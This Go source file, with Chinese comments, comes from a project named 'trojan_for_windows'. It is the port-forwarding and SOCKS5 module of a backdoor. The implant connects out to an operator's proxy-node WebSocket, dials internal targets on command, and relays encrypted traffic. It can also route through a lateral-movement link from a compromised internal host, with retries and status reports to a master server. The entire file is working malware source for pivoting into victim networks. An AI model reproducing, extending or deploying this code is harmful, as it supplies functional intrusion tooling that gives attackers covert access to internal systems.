package core

import (
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/gorilla/websocket"

	"trojan_for_windows/config"
	lat "trojan_for_windows/core/lateral"
	"trojan_for_windows/tools"
)

// 端口转发任务 0xB5。
//
// 任务内容格式（master 拼装，六段）：
//
//	代理节点控制ws地址|16位转发key|目标地址或 -|转发ID|mode(port|socks5)|transport(direct|lateral)
//
// 第 5/6 段可缺省（旧四段格式）：缺省 mode=port、transport=direct，行为与存量
// 完全一致。mode=socks5 时第 3 段为 "-"，真实目标由控制帧
// open|token|stream_key|target 动态下发；transport=lateral 时后门不直拨代理
// 节点，而是用横向链路 OPEN(connect) 的字节流承载控制与每条数据 WebSocket。
//
// 后门主动出站连接代理节点控制 WebSocket；代理节点每接受一个外部客户端就发送
// open|<stream_token>，后门先拨目标 TCP，再连数据 WebSocket，双向 AES 转发。
// 控制隧道断开后 5 秒重试；4001/4002/4003 或握手 401/404 永久退出。

const (
	proxyPingInterval = 25 * time.Second
	proxyPongWait     = 60 * time.Second
	proxyWriteWait    = 10 * time.Second
	proxyDialTimeout  = 10 * time.Second
	proxyRetryDelay   = 5 * time.Second
	proxyFrameChunk   = 32 * 1024
	proxyFinFrame     = "vbfwd1:fin"
	// proxyTargetDialTimeout 是单条 stream 的目标拨号上限（设计 §3：≤8 秒）。
	proxyTargetDialTimeout = 8 * time.Second
)

// 0xB5 第 5/6 段枚举（与 proxy_worker 侧一致）。
const (
	proxyModePort         = "port"
	proxyModeSOCKS5       = "socks5"
	proxyTransportDirect  = "direct"
	proxyTransportLateral = "lateral"
)

// 进程内去重：同一 forward_id 只允许一个转发循环。
var proxyRuns = struct {
	mu     sync.Mutex
	active map[string]bool
}{active: make(map[string]bool)}

// proxyTask 是 0xB5 任务内容的解析结果。
type proxyTask struct {
	wsAddr    string
	accessKey string
	// target 是固定目标；mode=socks5 时为 "-"，真实目标由 open 帧动态下发。
	target    string
	forwardID string
	// mode 取 port / socks5。
	mode string
	// transport 取 direct / lateral。
	transport string
	// lateralHostPort 是 transport=lateral 时控制/数据 WebSocket 的 host:port
	// （取自控制 ws 地址，作为横向链路 OPEN(connect) 的目标）。
	lateralHostPort string
}

// errProxyLateralWSS 表示横向代理隧道收到了 wss:// 控制地址：链路里只有
// 明文 ws 载体，按「不支持该功能」回报而不是当成参数错误。
var errProxyLateralWSS = errors.New("横向代理隧道仅支持 ws://，不支持 wss")

// parseProxyTask 解析并校验 0xB5 内容（兼容旧四段格式）。
func parseProxyTask(content string) (proxyTask, error) {
	parts := strings.SplitN(content, "|", 6)
	if len(parts) < 4 {
		return proxyTask{}, fmt.Errorf("期望至少四段，实际 %d 段", len(parts))
	}
	t := proxyTask{
		wsAddr:    strings.TrimSpace(parts[0]),
		accessKey: parts[1],
		target:    strings.TrimSpace(parts[2]),
		forwardID: parts[3],
		mode:      proxyModePort,
		transport: proxyTransportDirect,
	}
	if len(parts) >= 5 {
		if v := strings.TrimSpace(parts[4]); v != "" {
			t.mode = v
		}
	}
	if len(parts) >= 6 {
		if v := strings.TrimSpace(parts[5]); v != "" {
			t.transport = v
		}
	}
	if t.wsAddr == "" || len(t.accessKey) != 16 || t.target == "" || t.forwardID == "" {
		return proxyTask{}, fmt.Errorf("控制地址/转发key/目标/转发ID 非法")
	}
	if !strings.HasPrefix(t.wsAddr, "ws://") && !strings.HasPrefix(t.wsAddr, "wss://") {
		return proxyTask{}, fmt.Errorf("控制地址必须是 ws:// 或 wss://")
	}
	switch t.mode {
	case proxyModePort:
		if err := validateProxyTarget(t.target); err != nil {
			return proxyTask{}, err
		}
	case proxyModeSOCKS5:
		// 动态目标模式下第 3 段固定为 "-"；若给了别的值则作为 open 帧目标
		// 缺失时的回落固定目标，同样要求合法。
		if t.target != "-" {
			if err := validateProxyTarget(t.target); err != nil {
				return proxyTask{}, err
			}
		}
	default:
		return proxyTask{}, fmt.Errorf("未知目标模式 %q", t.mode)
	}
	switch t.transport {
	case proxyTransportDirect:
	case proxyTransportLateral:
		// 横向链路里的 WebSocket 走明文 ws（TLS 由链路 AEAD 保护，且链路
		// 认证的对端已是父级，没有可用的 TLS 终止点），wss 明确不支持。
		if strings.HasPrefix(strings.ToLower(t.wsAddr), "wss://") {
			return proxyTask{}, errProxyLateralWSS
		}
		hostPort, err := proxyWSHostPort(t.wsAddr)
		if err != nil {
			return proxyTask{}, err
		}
		t.lateralHostPort = hostPort
	default:
		return proxyTask{}, fmt.Errorf("未知数据面传输 %q", t.transport)
	}
	return t, nil
}

// Proxy 建立并维持一条端口转发。task_deal 以 goroutine 调用，可长期阻塞。
func Proxy(newkey string, task_type string, task_time int64, task_content string) string {
	task, err := parseProxyTask(task_content)
	if err != nil {
		// wss 不是参数错误而是能力边界：按「不支持该功能」回报，操作员能直接
		// 看出该改代理节点地址或改用直连。
		if errors.Is(err, errProxyLateralWSS) {
			TaskRetInfo(newkey, "不支持该功能："+err.Error(), task_time)
			return ""
		}
		TaskRetInfo(newkey, "端口转发参数错误："+err.Error(), task_time)
		return ""
	}
	// transport=lateral 要求后门本身是内网叶子（编译期写入了横向链路配置）。
	// 直连后门没有链路配置，按「不支持该功能」回报并继续运行（不崩）。
	if task.transport == proxyTransportLateral && config.LATERAL.LinkID == "" {
		TaskRetInfo(newkey, "不支持该功能：当前后门未配置横向链路", task_time)
		return ""
	}

	proxyRuns.mu.Lock()
	if proxyRuns.active[task.forwardID] {
		proxyRuns.mu.Unlock()
		TaskRetInfo(newkey, "转发任务已在运行", task_time)
		return ""
	}
	proxyRuns.active[task.forwardID] = true
	proxyRuns.mu.Unlock()
	defer func() {
		proxyRuns.mu.Lock()
		delete(proxyRuns.active, task.forwardID)
		proxyRuns.mu.Unlock()
	}()

	TaskRetInfo(newkey, "正在等待代理节点接入", task_time)

	var readyOnce sync.Once
	reportReady := func() {
		readyOnce.Do(func() { TaskRetInfo(newkey, "转发已建立", task_time) })
	}

	for {
		permanent, reason := proxyControlLoop(task, reportReady)
		if permanent {
			TaskRetInfo(newkey, reason, task_time)
			return ""
		}
		// 网络抖动/代理节点重启/链路重建：保持监听并重试同一 key。
		jitter := time.Duration(time.Now().UnixNano()%1000) * time.Millisecond
		time.Sleep(proxyRetryDelay + jitter)
	}
}

// proxyControlLoop 建立一条控制隧道并处理 open/error；返回是否永久退出。
func proxyControlLoop(task proxyTask, reportReady func()) (bool, string) {
	dialer := proxyWSDialer(task)
	ctrlURL := task.wsAddr + "?type=t&key=" + url.QueryEscape(task.accessKey)
	ws, resp, err := dialer.Dial(ctrlURL, nil)
	if err != nil {
		if resp != nil {
			status := resp.StatusCode
			_ = resp.Body.Close()
			switch status {
			case 401, 404:
				return true, "转发已关闭或代理节点拒绝接入"
			case 503:
				return false, "代理节点监听器未就绪"
			default:
				return true, fmt.Sprintf("代理节点握手失败（HTTP %d）", status)
			}
		}
		return false, "代理节点连接错误！" + err.Error()
	}
	defer ws.Close()

	ws.SetReadLimit(1 << 20)
	_ = ws.SetReadDeadline(time.Now().Add(proxyPongWait))
	ws.SetPingHandler(func(appData string) error {
		_ = ws.SetReadDeadline(time.Now().Add(proxyPongWait))
		return ws.WriteControl(websocket.PongMessage, []byte(appData), time.Now().Add(proxyWriteWait))
	})

	var writeMu sync.Mutex
	writeCtrl := func(msg string) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		_ = ws.SetWriteDeadline(time.Now().Add(proxyWriteWait))
		return ws.WriteMessage(websocket.TextMessage, []byte(msg))
	}
	// hello 用旧格式：旧节点要求精确匹配 "hello|proxyv1"，多一段会被拒。
	// 能力声明走节点回发的 ready 帧与随后的 cipher 帧（见下）。
	if err := writeCtrl("hello|proxyv1"); err != nil {
		return false, "控制隧道写入失败"
	}

	streams := newProxyStreamSet()
	defer streams.closeAll()

	readySeen := false
	// cipherVer 是协商出的密文格式版本：节点在 ready 帧里声明自己支持什么，
	// 本端回发 cipher 帧声明自己支持什么，双方都支持才用新格式。
	cipherVer := 0
	for {
		_, msg, err := ws.ReadMessage()
		if err != nil {
			if ce, ok := err.(*websocket.CloseError); ok {
				switch ce.Code {
				case 4001:
					return true, "转发已关闭"
				case 4002:
					return true, "转发任务已被新连接取代"
				case 4003:
					return true, "代理节点协议校验失败"
				case websocket.CloseGoingAway:
					return false, "代理节点停机，稍后重试"
				}
			}
			return false, "控制隧道断开"
		}
		_ = ws.SetReadDeadline(time.Now().Add(proxyPongWait))
		text := string(msg)

		if strings.HasPrefix(text, "ready|") {
			if !readySeen {
				readySeen = true
				reportReady()
				// 能力声明帧：走控制隧道（access_key 鉴权），链路上的攻击者
				// 无法伪造它。节点在 ready 帧的第四段声明自己支持 v3；
				// 本端据此回发自己的声明，双方协商完成。
				parts := strings.Split(text, "|")
				nodeVer := 0
				if len(parts) >= 4 {
					nodeVer, _ = strconv.Atoi(parts[3])
				}
				if nodeVer >= tools.CipherVersion3Int {
					_ = writeCtrl("cipher|" + strconv.Itoa(tools.CipherVersion3Int))
					cipherVer = tools.CipherVersion3Int
				}
			}
			continue
		}
		if !strings.HasPrefix(text, "open|") {
			continue
		}
		// 控制帧段数随模式与密文协商结果变化（见 parseProxyOpenFrame）：
		//   mode=port：  open|token|stream_key[|<密文格式版本>]
		//   mode=socks5：open|token|stream_key|<动态目标>[|<密文格式版本>]
		// stream_key 是代理节点为本 stream 铸发的一次性帧密钥（32 个十六进制
		// 字符），本端不持任何部署级共享密钥。帧里没带版本时用握手协商结果
		// （旧节点不发版本段），存量节点不受影响。
		go func(frame string, cv int) {
			fo, perr := parseProxyOpenFrame(frame, task.mode)
			if perr != nil {
				_ = writeCtrl("error|" + frame + "|控制帧格式非法")
				return
			}
			if fo.cipherVer == 0 {
				fo.cipherVer = cv
			}
			if err := handleProxyStream(task, fo, streams); err != nil {
				_ = writeCtrl("error|" + fo.token + "|" + err.Error())
			}
		}(text, cipherVer)
	}
}

// proxyOpenFrame 是 open 控制帧的解析结果。
type proxyOpenFrame struct {
	token     string
	streamKey string
	// target 是 mode=socks5 时动态下发的目标；空表示回落任务第 3 段。
	target string
	// cipherVer 是控制帧携带的密文格式版本（0 = 未携带）。
	cipherVer int
}

// parseProxyOpenFrame 解析 open 控制帧。mode 取 0xB5 的第 5 段：
//   - mode=port：open|token|stream_key[|<密文格式版本>]；
//   - mode=socks5：open|token|stream_key|<动态目标>[|<密文格式版本>]。
func parseProxyOpenFrame(frame, mode string) (proxyOpenFrame, error) {
	parts := strings.Split(strings.TrimPrefix(frame, "open|"), "|")
	if len(parts) < 2 || parts[0] == "" || parts[1] == "" {
		return proxyOpenFrame{}, fmt.Errorf("段数不足或令牌为空")
	}
	fo := proxyOpenFrame{token: parts[0], streamKey: parts[1]}
	if mode == proxyModeSOCKS5 {
		if len(parts) >= 3 {
			fo.target = strings.TrimSpace(parts[2])
		}
		if len(parts) >= 4 {
			fo.cipherVer, _ = strconv.Atoi(strings.TrimSpace(parts[3]))
		}
		return fo, nil
	}
	if len(parts) >= 3 {
		fo.cipherVer, _ = strconv.Atoi(strings.TrimSpace(parts[2]))
	}
	return fo, nil
}

// proxyWSDialer 构造连接代理节点的 WebSocket 拨号器。
//
// transport=lateral 时不让 gorilla 直接 net.Dial，而是在 NetDial 里用横向链路
// OPEN(connect) 打开一条到「代理节点 host:port」的字节流：控制 WS 与每条数据
// WS 各占一条 stream。流打开失败按既有 5 秒策略重试。
func proxyWSDialer(task proxyTask) *websocket.Dialer {
	d := &websocket.Dialer{HandshakeTimeout: proxyDialTimeout}
	if task.transport != proxyTransportLateral {
		return d
	}
	hostPort := task.lateralHostPort
	d.NetDial = func(network, addr string) (net.Conn, error) {
		lk, err := ensureLateralLink()
		if err != nil {
			return nil, fmt.Errorf("横向链路不可用：%v", err)
		}
		s, err := lk.OpenStream(lat.PurposeConnect, hostPort)
		if err != nil {
			return nil, fmt.Errorf("横向链路 OPEN(connect) 失败：%v", err)
		}
		return s, nil
	}
	return d
}

// proxyWSHostPort 从 ws:// 控制地址取出 host:port（横向链路 OPEN(connect) 的
// 目标）。wss 不支持：调用方已在解析阶段拒绝。
func proxyWSHostPort(wsAddr string) (string, error) {
	u, err := url.Parse(wsAddr)
	if err != nil {
		return "", fmt.Errorf("控制地址非法：%v", err)
	}
	if u.Scheme != "ws" {
		return "", fmt.Errorf("横向代理隧道仅支持 ws://")
	}
	host := u.Hostname()
	if host == "" {
		return "", fmt.Errorf("控制地址缺少主机名")
	}
	port := u.Port()
	if port == "" {
		port = "80"
	}
	return net.JoinHostPort(host, port), nil
}

// handleProxyStream 为目标连接与数据 WebSocket 建立双向转发。
// 目标拨号失败时返回错误，由控制循环回报 error 帧。
func handleProxyStream(task proxyTask, fo proxyOpenFrame, streams *proxyStreamSet) error {
	// 动态目标（mode=socks5 的 open 第 4 段）优先；缺失时回落任务固定目标。
	// 两者都没有（socks5 的 "-"）说明控制帧不完整，按失败回报。
	target := strings.TrimSpace(fo.target)
	if target == "" {
		target = task.target
	}
	if target == "" || target == "-" {
		return fmt.Errorf("目标缺失")
	}
	if err := validateProxyTarget(target); err != nil {
		return fmt.Errorf("目标非法：%v", err)
	}
	// 目标拨号必须早于数据 WS，且留出 token TTL 余量（≤8 秒）。
	tconn, err := net.DialTimeout("tcp", target, proxyTargetDialTimeout)
	if err != nil {
		return fmt.Errorf("目标连接失败：%v", err)
	}

	dws, err := dialProxyDataWS(task, fo.token)
	if err != nil {
		_ = tconn.Close()
		return fmt.Errorf("数据通道连接失败：%v", err)
	}

	// 帧密钥是代理节点下发的 per-stream 密钥（32 个十六进制字符，解码后 16 字节）。
	raw, decErr := hex.DecodeString(fo.streamKey)
	if decErr != nil || len(raw) != 16 {
		dws.Close()
		_ = tconn.Close()
		return fmt.Errorf("stream 密钥非法")
	}
	key := string(raw)
	s := &proxyStream{
		conn:      tconn,
		ws:        dws,
		key:       key,
		cipherVer: fo.cipherVer,
		token:     fo.token,
	}
	if !streams.add(s) {
		s.close()
		return nil
	}

	dws.SetReadLimit(1 << 20)
	_ = dws.SetReadDeadline(time.Now().Add(proxyPongWait))
	dws.SetPingHandler(func(appData string) error {
		_ = dws.SetReadDeadline(time.Now().Add(proxyPongWait))
		return dws.WriteControl(websocket.PongMessage, []byte(appData), time.Now().Add(proxyWriteWait))
	})

	go s.pumpTCP()
	go s.pumpWS()
	return nil
}

// dialProxyDataWS 连接数据 WebSocket。transport=lateral 时由 proxyWSDialer
// 在 NetDial 里为这条数据 WS 新开一条横向链路 stream。
func dialProxyDataWS(task proxyTask, token string) (*websocket.Conn, error) {
	dataURL := task.wsAddr + "?type=d&key=" + url.QueryEscape(task.accessKey) + "&stream=" + url.QueryEscape(token)
	dws, resp, err := proxyWSDialer(task).Dial(dataURL, nil)
	if err != nil {
		if resp != nil {
			_ = resp.Body.Close()
		}
		return nil, err
	}
	return dws, nil
}

// proxyStreamSet 跟踪本转发循环内的全部数据 stream，控制断开时统一关闭。
type proxyStreamSet struct {
	mu     sync.Mutex
	closed bool
	set    map[*proxyStream]struct{}
}

func newProxyStreamSet() *proxyStreamSet {
	return &proxyStreamSet{set: make(map[*proxyStream]struct{})}
}

func (s *proxyStreamSet) add(st *proxyStream) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		return false
	}
	s.set[st] = struct{}{}
	st.owner = s
	return true
}

func (s *proxyStreamSet) remove(st *proxyStream) {
	s.mu.Lock()
	delete(s.set, st)
	s.mu.Unlock()
}

func (s *proxyStreamSet) closeAll() {
	s.mu.Lock()
	s.closed = true
	list := make([]*proxyStream, 0, len(s.set))
	for st := range s.set {
		list = append(list, st)
	}
	s.set = make(map[*proxyStream]struct{})
	s.mu.Unlock()
	for _, st := range list {
		st.close()
	}
}

// proxyStream 是一条外部客户端流（由代理节点 open 触发）。
type proxyStream struct {
	owner *proxyStreamSet
	conn  net.Conn
	ws    *websocket.Conn
	key   string
	// cipherVer 是本 stream 协商出的密文格式版本（0 = 旧格式）。
	cipherVer int
	// token 是本 stream 的令牌：AAD 的内容标识——同一把密钥下的不同
	// stream 因此互不接受对方的帧。
	token string

	mu        sync.Mutex
	readDone  bool
	writeDone bool
	closeOnce sync.Once
}

func (s *proxyStream) pumpTCP() {
	buf := make([]byte, proxyFrameChunk)
	for {
		n, err := s.conn.Read(buf)
		if n > 0 {
			frame := s.encryptFrame(string(buf[:n]))
			_ = s.ws.SetWriteDeadline(time.Now().Add(proxyWriteWait))
			if werr := s.ws.WriteMessage(websocket.TextMessage, []byte(frame)); werr != nil {
				s.close()
				return
			}
		}
		if err != nil {
			if err == io.EOF {
				_ = s.ws.SetWriteDeadline(time.Now().Add(proxyWriteWait))
				_ = s.ws.WriteMessage(websocket.TextMessage, []byte(proxyFinFrame))
				s.markReadDone()
				return
			}
			s.close()
			return
		}
	}
}

func (s *proxyStream) pumpWS() {
	for {
		_, msg, err := s.ws.ReadMessage()
		if err != nil {
			s.close()
			return
		}
		_ = s.ws.SetReadDeadline(time.Now().Add(proxyPongWait))
		if string(msg) == proxyFinFrame {
			if tc, ok := s.conn.(*net.TCPConn); ok {
				_ = tc.CloseWrite()
			}
			s.markWriteDone()
			continue
		}
		plain, ok := s.decryptFrame(string(msg))
		if !ok || plain == "" {
			s.close()
			return
		}
		_ = s.conn.SetWriteDeadline(time.Now().Add(proxyWriteWait))
		if _, err := s.conn.Write([]byte(plain)); err != nil {
			s.close()
			return
		}
	}
}

func (s *proxyStream) markReadDone() {
	s.mu.Lock()
	s.readDone = true
	both := s.readDone && s.writeDone
	s.mu.Unlock()
	if both {
		s.close()
		return
	}
	time.AfterFunc(2*time.Minute, s.close)
}

func (s *proxyStream) markWriteDone() {
	s.mu.Lock()
	s.writeDone = true
	both := s.readDone && s.writeDone
	s.mu.Unlock()
	if both {
		s.close()
		return
	}
	time.AfterFunc(2*time.Minute, s.close)
}

func (s *proxyStream) close() {
	s.closeOnce.Do(func() {
		_ = s.ws.Close()
		_ = s.conn.Close()
		if s.owner != nil {
			s.owner.remove(s)
		}
	})
}

// validateProxyTarget 校验目标为 host:port。
func validateProxyTarget(target string) error {
	host, portStr, err := net.SplitHostPort(target)
	if err != nil || strings.TrimSpace(host) == "" {
		return fmt.Errorf("目标必须是 host:port")
	}
	p, err := strconv.Atoi(portStr)
	if err != nil || p < 1 || p > 65535 {
		return fmt.Errorf("目标端口非法")
	}
	return nil
}

// encryptFrame 按协商结果加密一帧数据。
//
// v3 用认证加密格式：AAD 绑定方向与 stream token，被篡改的帧无法跨
// stream 或跨方向重放。旧格式（未协商）沿用 AES-CBC——存量节点不受影响。
func (s *proxyStream) encryptFrame(plain string) string {
	if s.cipherVer >= tools.CipherVersion3Int {
		// 后门 → 节点方向是请求方向；节点按 req 解，跨方向帧会被 AAD 拒绝。
		return tools.AESEncryptV3(plain, s.key,
			tools.CipherAAD(tools.CipherAADDirectionRequest, s.token))
	}
	return tools.AESEncrypt(plain, s.key)
}

// decryptFrame 按协商结果解密一帧数据。
func (s *proxyStream) decryptFrame(msg string) (string, bool) {
	if s.cipherVer >= tools.CipherVersion3Int {
		// 节点 → 后门方向是响应方向；节点用 rsp 加密。
		plain, ok := tools.AESDecryptV3(msg, s.key,
			tools.CipherAAD(tools.CipherAADDirectionResponse, s.token))
		if !ok {
			return "", false
		}
		return plain, true
	}
	plain, ok := tools.AESDecryptSafe(msg, s.key)
	if !ok || plain == "" {
		return "", false
	}
	return plain, true
}
